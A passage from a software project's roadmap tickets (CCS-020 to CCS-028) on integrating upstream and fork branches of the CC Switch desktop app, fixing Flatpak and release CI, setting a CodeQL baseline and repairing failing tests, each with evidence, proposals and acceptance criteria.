- `src-tauri/src/proxy/providers/transform.rs:396` @upstream — keeps the legacy canonical-JSON form for prompt-cache stability
- `src-tauri/src/proxy/providers/transform.rs:1180` @upstream — test asserts a text array stays canonical JSON
- `src-tauri/src/proxy/providers/transform.rs:516` @cray — tool_result_text_parts flattens text-only arrays
- `src-tauri/src/proxy/providers/transform.rs:256` @pr1 — description serialized as t.get(description), which becomes null
- `src-tauri/src/proxy/providers/transform_responses.rs:255` @pr1 — same in the Responses bridge

**Proposal.** Port each commit into ir/chat.rs, ir/responses.rs and the streaming state machines instead of the replaced pairwise bodies (e.g. add .or_else(num("/prompt_cache_hit_tokens")) to ir::chat::decode_usage and the PR1 usage parser). Copy upstream's regression tests (e.g. transform_codex_chat.rs:2700, usage/parser.rs:1044-1100@upstream) as golden fixtures, and decide the content_filter and lenient-args policies once in ir::chat.

**Also covers**

- I2-10: Choose one tool_result-to-Chat representation and pin it with shared golden fixtures
- P3-06: Omit null tool descriptions in Chat/Responses request bridges and fix the IR golden
- P3-14: Wire or delete the dead request-side IR and re-scope PROV-19 to what shipped

**Acceptance criteria**

- [ ] Each listed upstream commit has a port PR or a written 'superseded by' note
- [ ] A DeepSeek usage fixture shows cache_read through ir::chat::decode_usage and usage/parser.rs
- [ ] A tool-result media fixture exists for every request bridge
- [ ] The same content_filter mapping is used in streaming and non-streaming paths
- [ ] A single conversion function in the integrated tree
- [ ] No outbound Chat/Responses tool contains description: null (assert in the roundtrip property tests)
- [ ] No #[allow(dead_code)] IR modules remain

Sources: P3-05 (spot-checked:confirmed), I2-10 (verified:confirmed), P3-06 (finder-reported), P3-14 (finder-reported)

### CCS-020 — Re-home upstream xAI Grok OAuth support in pipeline auth, transport and endpoint stages

`fix` · **P1** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity high · effort L · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-checked · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. xAI Grok OAuth re-homed in the pipeline auth, transport and endpoint stages (S19, S20, S26, S30).

**Problem.** After integration, xAI OAuth providers send the PROXY_MANAGED placeholder or a stale key to api.x.ai. The placeholder guard does not cover that host, so requests get 401s, fail over, and push breakers open. Users who set the full-URL flag on OAuth providers get malformed URLs.

**Verification notes.** resolve_auth ends in `_ => {}` (pipeline/auth.rs:64@pr1), should_preserve_exact_header_case excludes only copilot/codex_oauth (transport.rs:73@pr1), Route::resolve honours is_full_url for every provider (endpoint.rs:34@pr1), and is_managed_account_upstream_url lists only githubcopilot.com and chatgpt.com (headers.rs:473-484@pr1). PR #1 has no XaiOAuth anywhere. Upstream dbb5bd153/b7da894b3 add XaiOAuth resolution (forwarder.rs:1853), is_full_url off for codex/xai OAuth (1177-1183), the api.x.ai /v1/ guard (3508), non-retryable auth errors (2789) and the header-case exclusion (3530).

**Evidence**

- `src-tauri/src/proxy/pipeline/auth.rs:64` @pr1 — wildcard arm: an XaiOAuth strategy silently falls through with the placeholder key
- `src-tauri/src/proxy/pipeline/transport.rs:72` @pr1 — preserve-header-case only excludes codex_oauth
- `src-tauri/src/proxy/pipeline/endpoint.rs:34` @pr1 — is_full_url honoured for OAuth providers
- `src-tauri/src/proxy/pipeline/headers.rs:473` @pr1 — managed-account URL list lacks api.x.ai

**Proposal.** Add an XaiOAuth arm (XaiOAuthState, managed_account_id_for("xai_oauth")) to resolve_auth and replace `_ => {}` with explicit variants. Extend transport.rs, endpoint.rs (PR #1 does not yet force is_full_url off for codex_oauth either), headers.rs and the retry classification, and port the xAI Responses sanitize/namespace-flatten into body.rs; port upstream's xai_oauth tests (forwarder.rs:4679, 4278@upstream).

**Acceptance criteria**

- [ ] resolve_auth handles every AuthStrategy variant explicitly (no wildcard)
- [ ] Stage tests cover xAI header case, full-URL suppression and the placeholder guard for api.x.ai
- [ ] xAI Responses sanitize tests from upstream pass through body.rs

Sources: P3-03 (spot-checked:confirmed)

### CCS-021 — Integrate upstream's Pi app through PR #1's adapter, form, preset and ingest registries

`fix` · **P1** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity medium · effort L · applies to `integration`

Status: main **not-checked** · PR #1 **present** · cray not-checked · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. Pi integrated through the adapter, form, preset, ingest, session, policy and Flatpak registries (S02-S36; 1d80bda7f, 43ad4a2df, ce9592d4f).

**Problem.** Benefit: fork users get upstream 3.20's ninth app, and it proves the adapter abstraction (CFG-35/PRODUCT-64). Cost of not doing this deliberately: after the merge the crate fails to compile on non-exhaustive matches. If those are patched with `_ =>` fallbacks, Pi providers silently skip live writes, catalog patches and typed bindings.

**Verification notes.** 84e75ad24 (#6064) touches 155 files (+18765/-912), and 40d747c00 (#6463) 17 files (+1705). 17 upstream Rust files contain AppType::Pi. upstream services/provider/pi.rs is 862 lines and session_usage_pi.rs 1537. PR #1 adapters/mod.rs:225-236 adapter_for has no Pi arm, CATALOG_APPS (catalog.rs:43-53) lacks 'pi', and presetRegistry.ts PresetTypeMap (44-54) and SOURCES (74-86) lack pi. Severity lowered: the exhaustive Rust matches and the mapped type SOURCES:{[K in AppId]} produce compile/typecheck errors once AppType::Pi/AppId 'pi' arrive. These are feature-integration gaps the toolchain will flag, not silent data risks. Only CATALOG_APPS (a &[&str]) and runtime string lists would silently miss Pi.

**Evidence**

- `src-tauri/src/adapters/mod.rs:225` @pr1 — adapter_for: exhaustive match with no Pi arm
- `src-tauri/src/services/catalog.rs:43` @pr1 — CATALOG_APPS lacks pi
- `src/config/presetRegistry.ts:74` @pr1 — SOURCES is mapped over AppId and needs a pi source
- `src/config/presetRegistry.ts:44` @pr1 — PresetTypeMap lacks pi
- `src-tauri/src/app_config.rs:394` @upstream — AppType::Pi added by 84e75ad24 (155 files, +18,765).
- `src/config/apps.ts:186` @pr1 — APP_REGISTRY is Readonly<Record<AppId, AppDefinition>>, so every app id needs an entry.

**Proposal.** Add src-tauri/src/adapters/pi.rs implementing AppAdapter over upstream's pi_config and services/provider/pi.rs, and register it in adapter_for/all adapters. Add src/components/providers/forms/adapters/pi.tsx. Add 'pi' to PresetTypeMap/SOURCES (piProviderPresets), CATALOG_APPS and the specta bindings. Implement session_usage_pi as a SessionSource writing through session_usage/ingest.rs; upstream's session_usage_dedup table comes with I2-01. Carry over visibleApps.pi and piConfigDir. Add #![warn(clippy::wildcard_enum_match_arm)] in adapters/mod.rs. Grep for string app lists ("hermes",) to find the non-type-checked sites.

**Also covers**

- I1-11: Add a Pi AppAdapter and APP_REGISTRY entry when upstream's Pi app meets PR #1

**Acceptance criteria**

- [ ] Upstream's Pi CRUD, switch and live-write tests pass through the adapter registry
- [ ] Pi presets are selectable with stable pi:<slug> ids
- [ ] Pi session usage imports through the ingest writer and is deduplicated across sources
- [ ] adapters/ contains no wildcard AppType arms
- [ ] The build and the adapter contract suite pass with AppType::Pi.

Sources: I2-08 (verified:confirmed), I1-11 (verified:confirmed)

### CCS-022 — Adopt upstream's session importers behind one usage writer, read pool and byte cursor

`refactor` · **P1** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity medium · effort L · applies to `integration`

Status: main **not-checked** · PR #1 **present** · cray not-checked · upstream fixed · depends on CCS-002, CCS-004

Ticket status (2026-12-16): **done**. Upstream session importers kept; PR #1's writer fitted around them and its own v18 byte cursor dropped for upstream's (S09).

**Problem.** If the conflict (1253 lines in session_usage_codex.rs, 887 in session_usage.rs) is resolved toward PR #1, forked and resumed Codex sessions keep re-counting the parent rollout's tokens, inflating Codex usage and cost on the dashboard. If it is resolved toward upstream, PR #1's per-file transactions, snapshot upserts and single-flight sync are bypassed for Codex. Keeping both cursor designs leaves two column pairs that can disagree after a file is rewritten rather than appended to.

**Verification notes.** session_usage_codex.rs is 1161 lines on main, 3454 upstream and 1171 on PR #1. Upstream has 8 non-merge commits on it: df3e07edb, 56fb46c09, 59a2bd104, baf07a270, e4b03a38c, 45f9e8190, 45b9a952a and eb105eae7. The finding lists 7 SHAs and omits eb105eae7 (coalesced sync notifications). PR #1 has 2 commits on session_usage_codex.rs and 6 on session_usage.rs; upstream has 8 and 7. PR #1 still uses forked_from_id / thread_settings_applied heuristics (session_usage_codex.rs:93,147,164). Upstream v16 (schema.rs:1559) calls reset_codex_usage_on_conn. The cursor columns differ: PR #1 ingest.rs:383 uses byte_offset/prefix_hash, upstream v18 uses last_byte_offset/last_tail_fingerprint.

**Evidence**

- `src-tauri/src/services/session_usage_codex.rs:79` @pr1 — main-era fork heuristics (forked_from_id / thread_settings_applied)
- `src-tauri/src/services/session_usage/ingest.rs:383` @pr1 — PR #1 byte cursor (byte_offset/prefix_hash)
- `src-tauri/src/services/session_usage_codex.rs:1` @upstream — 3454 lines: token-prefix fork alignment, interleaved counters, byte cursor
- `src-tauri/src/database/schema.rs:1559` @upstream — v16 resets Codex usage to rebuild with alignment
- `src-tauri/src/database/usage_writer.rs:28` @pr1 — capacity 4096, MAX_BATCH 256, no timed flush, no fallback
- `src-tauri/src/database/read_pool.rs:9` @pr1 — read-only pool of 2
- `src-tauri/src/proxy/usage/writer.rs:58` @cray — capacity 8192, 250 ms flush interval, WriterGone inline fallback
- `src-tauri/src/database/mod.rs:140` @cray — second ReadPool, enable_wal (100), checkpoint_wal (364) on schema 15

**Proposal.** Take upstream's session_usage_codex.rs/session_usage.rs. Replace their direct INSERT/cursor UPDATE statements with calls to PR #1's session_usage/ingest.rs writer (SVC-20 is PARTIAL in the roadmap). Switch ingest.rs's ByteCursor to last_byte_offset/last_tail_fingerprint, with the fork-DB copy step in I2-01. Run reset_codex_usage_on_conn once for fork-lineage DBs. Port upstream's fixtures for interleaved counters (#5854), fork alignment and growing rollouts (#7219).

**Also covers**

- P4-08: Pick one usage writer, read pool and session byte cursor across PR1, cray and upstream

**Acceptance criteria**

- [ ] Upstream's session_usage_codex tests pass in the integrated tree
- [ ] A forked-rollout fixture is counted once
- [ ] The schema has only one byte-cursor column pair
- [ ] Every importer (Claude, Codex, Gemini, OpenCode, Pi) writes through the ingest writer
- [ ] The decision record is merged and cray's writer/pool commits are marked superseded

Sources: I2-11 (verified:confirmed), P4-08 (finder-reported)

### CCS-023 — Harvest trusting-cray: map its unique fixes onto slices, record behaviour decisions, then archive it

`improve` · **P1** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity medium · effort L · applies to `integration`

Status: main **not-checked** · PR #1 **not-applicable** · cray present · upstream not-checked · depends on CCS-004

Ticket status (2026-12-16): **partial**. docs/integration/cray-map.md classifies all 133 cray commits, cray-decisions.md records D1-D7, three fixes re-landed with tests (B03). Remaining: check the 73 follow-up rows, the cray frontend features and proxy client token (D7); maintainer archives the cray branch.

**Problem.** Landing cray as a third branch would triple the conflict work and create competing implementations of the proxy breaker, DB pool and writer.

**Verification notes.** cray has 133 non-merge commits on main. merge-tree file counts: PR #1 vs cray 148, upstream (bd247a4 and d695a2d77) vs cray 69; I did not recount hunks. cray database/mod.rs: SCHEMA_VERSION=15 (line 60), WAL enable (91-105), struct ReadPool (140). Cited commits exist: e58b697fb (WAL), 078419dad (read pool), 618aa5d54 (client token for remote peers), 2e719a5cd (batched usage-log writer). The unique items exist in cray: floating-promise fixes (c77f5020c, cd5941e46, e212b3dc3, f7bf12fb6, a64c49cec), useEditableResource (a7f6991c9, 5d051ceb5), IntegerField (ed5eca989, 5ea2dfba1, cd9fa1d26), UTF-8 tail seek (9926bcc5b), non-UTF-8 Codex jsonl (d8a66489b), stdout log fallback (4a82a82cb), relative sqlite_home (7cae7351a), and a partial-JSONL-line fix (a1a70ed3e). None of useEditableResource/IntegerField exists in PR #1's src/.

**Evidence**

- `src-tauri/src/database/mod.rs:91` @cray — WAL switch (e58b697fb); ReadPool at line 140 (078419dad). Both duplicate PR #1 wave-2 DB work.
- `src-tauri/src/database/mod.rs:60` @cray — cray stays on schema 15.
- `src-tauri/src/proxy/providers/transform.rs:617` @pr1 — PROV-15 flattens text tool_result (cray 6ad5dda5f agrees)
- `src-tauri/src/proxy/providers/transform.rs:396` @upstream — keeps canonical JSON for prompt-cache stability
- `src-tauri/src/deeplink/parser.rs:430` @pr1 — empty branch= is an error; cray treats it as unset
- `src-tauri/src/mcp/validation.rs:23` @pr1 — type:null treated as absent; cray rejects
- `src-tauri/src/commands/blocking.rs:57` @cray — MUTATION_LOCK design superseded by PR #1 helpers (port narrowly in H9)
- `src-tauri/src/proxy/request_guard.rs:31` @cray — request_guard/client_auth superseded by PR #1 access_guard (keep only the aliases, H6)
- `src-tauri/src/database/dao/usage_rollup.rs:24` @pr1 — now - N*24h then date_naive (upstream identical :20-27)
- `src-tauri/src/codex_state_db.rs:106` @pr1 — resolve_user_path: relative sqlite_home -> PathBuf::from(raw), relative to process cwd

**Proposal.** Write docs/integration/cray-map.md listing each of the 133 cray commits as duplicate-of-PR1 / unique -> target slice / drop. Push archive ref refs/archive/cray/2e719a5 and close the branch. Re-land unique items as small follow-up PRs after the matching PR #1 slice lands, re-based on post-sync main: the 5 floating-promise commits, IntegerField x3, useEditableResource x2, 9926bcc5b, d8a66489b, a1a70ed3e, 4a82a82cb and 7cae7351a.

**Also covers**

- I3-16: Record behaviour-conflict decisions between cray, PR #1 and upstream before porting
- I3-17: Archive claude/trusting-cray-cah63j after filing the harvest tickets; do not merge it
- I3-13: Port small cray backend fixes: DST rollup, sqlite_home, prompt IDs, UTF-8 restore, WAL
- I3-15: Port cray frontend fixes for stale state, silent errors and number parsing

**Acceptance criteria**

- [ ] The mapping covers all 133 cray commits with a keep or drop decision.
- [ ] Unique fixes are open as follow-up PRs against main.
- [ ] The cray branch is archived.
- [ ] Decision table committed under docs/roadmap/
- [ ] Archive tag exists
- [ ] Each item has a regression test (DST test with a fixed US-Eastern test zone)
- [ ] Each item has a component or unit test ported from cray

Sources: I1-22 (verified:confirmed), I3-16 (finder-reported), I3-17 (finder-reported), I3-13 (finder-reported), I3-15 (finder-reported)

### CCS-024 — Ship release notes and rollback paths for every user-visible default PR #1 changes

`improve` · **P1** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity medium · effort S · applies to `integration`

Status: main **not-checked** · PR #1 **present** · cray not-checked · upstream not-checked · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B03 (fe1e7a4a9). Release notes and rollback paths in docs; linking accepted issues is a maintainer step.

**Problem.** Without notes these look like regressions:
- On two synced devices, tokens, the proxy URL and project bindings silently stop propagating.
- WSL, Docker and LAN clients of the local proxy start getting 401.
- Restoring an old backup no longer rolls back usage.
- Config directories move for users who set the env variables.

**Verification notes.** These verified on PR #1. The setting_keys.rs registry marks as Device: the proxy access token, global_proxy_url, the pricing seed version, usage/stream-check retention, project_bindings, current_profile_id_*, profile_baseline_* and others. backup.rs uses it for sync export/restore (backup.rs:101,351,966). PROXY_CONFIG_DEVICE_COLUMNS is at backup.rs:89. restore_from_backup defaults preserve_usage=true (backup.rs:1489-1491, DB-42). BackupListSection.tsx:463 has checkboxDefaultChecked. access_guard.rs:101-109 treats only loopback as local. Main's backup.rs:19-35 skips only whole tables. All cited commits exist with matching subjects: 8f74cb888, 087f389f6, 08bd5242c, 01b4f40b5, 3bfdeb7ff, 269d35902, 126bd5c96, c98de1441, 25426f19b, 509685a1e. Small nuance: the proxy token and project_bindings are fork-new, so for v3.17 users only global_proxy_url, retention and current_profile_id_* 'stop propagating'. is_device_local itself (setting_keys.rs:260) is test-only (allow(dead_code)); the runtime filter uses the registry from backup.rs.

**Evidence**

- `src-tauri/src/database/setting_keys.rs:260` @pr1 — is_device_local: tokens, global proxy URL, retention, project bindings and current_profile_id_* no longer sync (8f74cb888, step 82).
- `src-tauri/src/database/backup.rs:89` @pr1 — PROXY_CONFIG_DEVICE_COLUMNS are never taken from a sync download or a restored backup.
- `src-tauri/src/database/backup.rs:1491` @pr1 — restore_from_backup keeps local usage by default (DB-42).
- `src/components/settings/BackupListSection.tsx:463` @pr1 — The keep-usage checkbox defaults to checked (087f389f6).
- `src-tauri/src/settings.rs:810` @pr1 — externalize_for_disk clears the WebDAV password, S3 secret and passphrase from settings.json.
- `src-tauri/src/secrets/sync_credentials.rs:32` @pr1 — Keychain accounts sync.webdav.password, sync.s3.secret-access-key and sync.encryption.passphrase.
- `CONTRIBUTING.md:90` @pr1 — Open an issue first for new features.
- `CONTRIBUTING.md:125` @pr1 — Drive-by PRs with no discussion, especially AI-generated ones, may be closed.

**Proposal.** Create docs/release/behaviour-changes.md from the strategy table, with one row per flipped default: device-local settings keys (8f74cb888), proxy_config device columns, restore keeps usage (DB-42/087f389f6), non-loopback proxy token (08bd5242c/SEC-01), CODEX_HOME/CLAUDE_CONFIG_DIR/GEMINI_CLI_HOME/XDG_CONFIG_HOME (01b4f40b5/CFG-12), deep-link opt-in (3bfdeb7ff), rustls (269d35902/126bd5c96), CSP (c98de1441), serde_norway (25426f19b) and Flatpak grants (509685a1e/SEC-19). Each slice PR adds its row with a rollback. Add one-time notices in the sync panel (device-local keys) and the proxy panel (token required for non-loopback clients).

**Also covers**

- I1-19: Give users a way back from keychain-held sync credentials before downgrading
- I1-21: Open an issue per PR #1 feature cluster and land features after the fix trains

**Acceptance criteria**

- [ ] Every table row has a release-note entry and a named rollback.
- [ ] Notes are reviewed before each pre-release.
- [ ] Both in-app notices ship.
- [ ] The action restores plaintext credentials into settings.json (test).
- [ ] Each feature slice links an accepted issue.

Sources: I1-20 (verified:confirmed), I1-19 (verified:confirmed), I1-21 (verified:confirmed) · previous roadmap: CFG-12, CMD-04, DB-28, DB-42, SEC-01, SEC-06, SEC-19, SVC-04

### CCS-025 — Fix the Flatpak build (libdbusmenu typelib, EOL GNOME 48) and allow Secret Service access

`fix` · **P1** · M0 · track B (Release engineering and CI) · severity medium · effort M · applies to `integration`

Status: main **present** · PR #1 **present** · cray present · upstream present

Ticket status (2026-12-16): **partial**. GNOME 50 runtime, dbusmenu, digest-pinned image and Secret Service talk-name in place, Flatpak smoke job added and manifest pinned by tests (B02). Remaining: confirm the Flatpak CI jobs green, and the tray icon and keyring-stored WebDAV password on a desktop session.

**Problem.** Build .flatpak fails on every PR that touches Flatpak paths and on pushes to main. No Flatpak artifact is produced. Shipping on an EOL runtime means no platform security updates, and Flathub would reject the submission. A mutable tag on a privileged container is a supply-chain risk.

**Verification notes.** The flatpak job log shows `install: cannot create regular file '/usr/lib/x86_64-linux-gnu/girepository-1.0/Dbusmenu-0.4.typelib': Read-only file system` (job-124797964376.log:1287-1288) and GNOME 48 end-of-life notices (290-301). The libdbusmenu-gtk3 config-opts (flatpak/com.ccswitch.desktop.yml:74-78@pr1) do not disable introspection, runtime-version is '48' (line 5), and flatpak.yml:71-72@pr1 uses the mutable gnome-48 tag with --privileged. Caveat: df7d66c1a added both the 46->48 bump and the flatpak workflow, so no earlier CI run proves the module passed on 46; main, cray and upstream still use EOL runtime 46 with the same module.

**Evidence**

- `flatpak/com.ccswitch.desktop.yml:70` @pr1 — libdbusmenu-gtk3 module
- `flatpak/com.ccswitch.desktop.yml:74` @pr1 — config-opts lack introspection/vala disables
- `flatpak/com.ccswitch.desktop.yml:5` @pr1 — runtime-version '48' (EOL)
- `.github/workflows/flatpak.yml:71` @pr1 — mutable gnome-48 image tag, run --privileged (72)
- `flatpak/com.ccswitch.desktop.yml:10` @pr1 — finish-args: no --talk-name=org.freedesktop.secrets
- `src-tauri/Cargo.toml:122` @pr1 — keyring sync-secret-service on Linux
- `src-tauri/src/secrets/sync_credentials.rs:131` @pr1 — fallback keeps secret in settings.json with a warning
- `flatpak/README.md:12` @pr1 — Known limitations omit the keychain

**Proposal.** Add --enable-introspection=no, --disable-vala, --disable-tests, --disable-gtk-doc to libdbusmenu-gtk3 config-opts (or make-install-args typelibdir=/app/lib/girepository-1.0). Move to a supported GNOME runtime (49+) and pin the flatpak-github-actions image by digest.

**Also covers**

- I1-16: Fix the Flatpak CI build: move off GNOME 48 and disable libdbusmenu introspection
- I4-07: Grant Flatpak access to Secret Service so sync credentials leave settings.json
- P1-17: Allow org.freedesktop.secrets in the Flatpak manifest so the keychain vault works

**Acceptance criteria**

- [ ] Build .flatpak job green
- [ ] Built bundle launches and shows the tray icon in a smoke run
- [ ] Manifest uses a supported runtime and the CI image is digest-pinned
- [ ] The Flatpak CI job is green.
- [ ] In a Flatpak build with gnome-keyring, the WebDAV password is stored in the keyring and settings.json contains an empty password with the keychain flag set
- [ ] In the Flatpak build, vault status reports the keychain available and enabling succeeds

Sources: I4-05 (spot-checked:confirmed), I1-16 (verified:confirmed), I4-07 (finder-reported), P1-17 (verified:confirmed) · previous roadmap: CI-23, CI-44, PRODUCT-01, SEC-19

### CCS-026 — Establish a CodeQL baseline: config + paths-ignore, dismiss triaged FPs, make it a required check

`improve` · **P1** · M0 · track B (Release engineering and CI) · severity medium · effort M · applies to `integration`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-010

Ticket status (2026-12-16): **partial**. CodeQL config, paths-ignore and an in-repo SARIF filter for inline test modules; substring host checks fixed (B02, B10). Remaining (maintainer): triage and dismiss the baseline alerts, add a ruleset requiring CodeQL, verify with a test PR; then drop continue-on-error on the Rust leg.

**Problem.** The gate CI-27 introduced cannot be enforced today. Either PR #1 merges over a red CodeQL check, which teaches reviewers to ignore it, or every future PR that touches these files re-surfaces the same false positives. Real findings such as I-F1 and I-F2 get lost among the 66.

**Verification notes.** codeql.yml@pr1 has no config-file, paths-ignore or query-filters (init at lines 42-47, queries: security-extended) and sets continue-on-error for rust (31); pr1-ci/codeql-annotations.json holds 66 annotations. The test-code count is overstated: 15 alerts are in test code, not 20 (12 inside inline #[cfg(test)] modules of 8 files plus 3 under tests/ and src-tauri/tests), though the subtotals of 5 of 9 hard-coded-crypto and 8 of 43 logging alerts are correct. The lib.rs:839, :1624 and :1657 alerts are production code, not tests.

**Evidence**

- `.github/workflows/codeql.yml:31` @pr1 — continue-on-error for rust, no config-file
- `.github/workflows/codeql.yml:47` @pr1 — queries: security-extended, no paths-ignore/query-filters
- `src-tauri/src/services/webdav.rs:531` @pr1 — example inline-test FP
- `tests/components/AddProviderDialog.test.tsx:244` @pr1 — example test-path FP
- `src-tauri/src/lib.rs:839` @pr1 — 'Hard-coded cryptographic value' false positive on generate_handler!.
- `src-tauri/src/secrets/envelope.rs:173` @pr1 — False positive: the zeroed salt buffer is immediately filled by OsRng.fill_bytes.
- `src/config/codingPlanProviders.ts:22` @pr1 — Regex-anchor alert on a line last changed on main (blame).
- `docs/roadmap/board.html:327` @pr1 — Alert 1: DOM text reinterpreted as HTML (static data).
- `.github/workflows/codeql.yml:43` @pr1 — init without config-file / paths-ignore
- `src/components/providers/forms/adapters/claude.tsx:155` @pr1 — baseUrl.includes("githubcopilot.com")

**Proposal.** Add .github/codeql/codeql-config.yml with paths-ignore for docs/roadmap/**, tests/**, src-tauri/tests/** and reference it via config-file. Rust inline test modules need a SARIF filter or a move to sibling tests.rs files, because paths-ignore cannot exclude #[cfg(test)] blocks. Then dismiss the remaining production FPs and add a code-scanning ruleset.

**Also covers**

- I1-17: Land the CodeQL workflow alone first and triage its 66-alert baseline
- I4-06: Establish a CodeQL baseline, ignore non-product paths, fix substring host checks
- P1-06: Triage CodeQL alerts in PR #1 secrets code: dismiss false positives, key the digests
- I5-05: Make crypto-buffer and OAuth test-seam intent explicit to retire 'hard-coded key/salt' and 'cleartext transmission' alerts
- I5-10: Escape priority/verdict in docs/roadmap/board.html and keep generated roadmap artifacts out of scans
- I5-11: Fix dev-script escaping and broken test assertions flagged by CodeQL (#2, #3, #10, #11)

**Acceptance criteria**

- [ ] A re-run of CodeQL on PR #1 after the fixes reports 0 open alerts at severity High or above
- [ ] codeql.yml references a config file; the SARIF filter step is pinned by SHA
- [ ] A ruleset requires CodeQL results on main; a test PR that introduces a real hard-coded key in src-tauri/src is blocked
- [ ] Each dismissed alert has a reason that cites this triage cluster
- [ ] main has 0 untriaged code-scanning alerts.
- [ ] CodeQL check green on a no-op PR after the main baseline exists
- [ ] No open CodeQL alerts on PR #1 in src-tauri/src/secrets, services/sync_protocol.rs, commands/bindings.rs or lib.rs:839

Sources: I5-04 (spot-checked:partially), I1-17 (verified:partially), I4-06 (finder-reported), P1-06 (verified:confirmed), I5-05 (finder-reported), I5-10 (finder-reported), I5-11 (finder-reported) · previous roadmap: CI-27, CI-32

### CCS-027 — Release/nightly workflows: trigger R2 sync, fix asset names, tag concurrency, nightly S3 guard, smoke visibility

`fix` · **P1** · M0 · track B (Release engineering and CI) · severity high · effort L · applies to `integration`

Status: main **not-applicable** · PR #1 **not-applicable** · cray not-applicable · upstream not-applicable

Ticket status (2026-12-16): **partial**. Release/nightly fixes (asset names, tag concurrency, no cache restore, nightly S3 guard, smoke visibility, version preflight, Pages gate, updater endpoint check in sync-r2) (B02, B04). Remaining: confirm sync-r2 on the next stable promotion (R2 secrets); verify stage still restores Rust caches; STATUS.md item left as documented.

**Problem.** In a repo with R2 secrets, every release published by the merged release.yml would leave dl.ccswitch.io/latest.json on the previous version. The in-app updater checks that endpoint first, so no user would be offered the update, and the download page would also be stale.

**Verification notes.** Upstream sync-r2.yml:22-24 triggers only on `release: types: [released]` (plus workflow_dispatch), and its header (14-17) warns that the updater stops at the first parsing endpoint; upstream tauri.conf.json:61 lists dl.ccswitch.io first and release.yml:604@upstream publishes prerelease: true for human promotion. PR #1 release.yml:1155-1167 publishes with `gh release edit --draft=false --latest` using GITHUB_TOKEN, and events created by GITHUB_TOKEN do not start other workflows, so after integration `released` would never fire. PR #1 itself has no sync-r2.yml and only the GitHub endpoint (tauri.conf.json:60-61@pr1), so this is an integration hazard.

**Evidence**

- `.github/workflows/sync-r2.yml:23` @upstream — on: release: types: [released]
- `.github/workflows/sync-r2.yml:14` @upstream — caveat: updater stops at first endpoint whose response parses
- `src-tauri/tauri.conf.json:65` @upstream — https://dl.ccswitch.io/latest.json is the first endpoint
- `.github/workflows/release.yml:1154` @pr1 — publishes with gh release edit using GITHUB_TOKEN
- `.github/workflows/release.yml:489` @pr1 — macOS VERSION=GITHUB_REF_NAME
- `.github/workflows/release.yml:655` @pr1 — Windows $VERSION = GITHUB_REF_NAME
- `.github/workflows/release.yml:738` @pr1 — Linux VERSION=GITHUB_REF_NAME, cp into release-assets/CC-Switch-${VERSION}-...
- `.github/workflows/release.yml:780` @pr1 — smoke-deb path uses ref name
- `.github/workflows/release.yml:51` @pr1 — cancel-in-progress: true for group release-${{ github.ref_name }}
- `.github/workflows/release.yml:1124` @pr1 — Create draft release with assets

**Proposal.** Make sync-r2.yml `on: workflow_call` (input tag, explicit R2 secrets) plus workflow_dispatch, and call it from release.yml after the publish step for non-prerelease tags. Extend the 'Check the updater endpoint serves this release' step (release.yml:1169@pr1) to check dl.ccswitch.io/latest.json too.

**Also covers**

- I4-10: Derive release asset names from a sanitized version so branch dry runs work
- I4-12: Stop release concurrency from cancelling an in-flight tag release
- I4-15: Skip the pnpm-store cache in signing release builds
- I4-11: Gate the Pages deploy job until GitHub Pages is enabled for the repository
- I4-09: Fix nightly S3 guard, make tauri-smoke failures visible, pin tauri-driver
- I4-16: Stop STATUS.md from marking red or never-run CI tickets as DONE
- X3-02: Fail the release on missing updater artifacts and verify latest.json signatures
- X3-01: Scope release signing secrets to one step and drop contents:write from build jobs
- X3-03: Guard tag/app-version equality, single-source the version, document promotion

**Acceptance criteria**

- [ ] A release run finishes with dl.ccswitch.io/latest.json version equal to the tag
- [ ] The release run fails if any updater endpoint serves an older version
- [ ] sync-r2 actions are SHA-pinned
- [ ] Dry runs from main and from claude/x both finish with consistently named assets
- [ ] Dispatching on a tag during a running release queues instead of cancelling
- [ ] release.yml logs show no cache restore for the pnpm store
- [ ] Merging PR #1 produces no failing Pages run on main

Sources: I4-14 (spot-checked:confirmed), I4-10 (finder-reported), I4-12 (finder-reported), I4-15 (finder-reported), I4-11 (finder-reported), I4-09 (finder-reported), I4-16 (finder-reported), X3-02 (finder-reported), X3-01 (finder-reported), X3-03 (finder-reported)

### CCS-028 — Fix main's baseline: root-safe export test, poisoned test mutex, Node 22 in CI, missing locale keys

`fix` · **P1** · M0 · track B (Release engineering and CI) · severity medium · effort L · applies to `main+pr1`

Status: main **present** · PR #1 **partial** · cray fixed · upstream not-checked

Ticket status (2026-12-16): **done**. Done in B01 (a33271a5f, 0bc4e0243).

**Problem.** On main (v3.17.0) `cargo test` fails 26 tests in tests/import_export_sync.rs when it runs as root (containers, some CI runners). export_sql_returns_error_for_invalid_path expects writing to /nonexistent/directory to fail, but root can create it. The panic poisons the shared test_mutex(), and the other 25 tests then fail with PoisonError. CI runs `cargo test` without --no-fail-fast, so one failure hides the rest. CI and release use Node 20 while .node-version pins 22.12.0. CONTRIBUTING documents `pnpm lint`, but there is no ESLint config or script. 10 t() keys used in code are missing from en.json, zh-TW lacks 30 settings.tool* keys, and vitest prints MSW unhandled-request and unknown-DOM-prop warnings (darkMode, showValidation).

**Verification notes.** Reproduced locally in this session's baseline run.

**Evidence**

- `src-tauri/tests/import_export_sync.rs:1166` @main — invalid-path test assumes non-root
- `src-tauri/tests/support.rs:65` @main — shared test_mutex() is poisoned by one panic
- `.github/workflows/ci.yml:24` @main — node-version 20 vs .node-version 22.12.0
- `.github/workflows/release.yml:38` @main — node-version 20
- `src-tauri/tests/support.rs:10` @main — fixed temp_dir()/cc-switch-test-home, remove_dir_all at 12
- `src-tauri/tests/proxy_commands.rs:14` @main — .lock().expect("acquire test mutex") (111 call sites)
- `.github/workflows/ci.yml:102` @main — clippy without --all-targets
- `.github/workflows/ci.yml:105` @main — cargo test without --locked
- `.github/workflows/ci.yml:11` @main — cancel-in-progress also on main
- `src/hooks/useProxyStatus.ts:72` @main — t('proxy.server.stopped', {defaultValue: '代理服务已停止'})

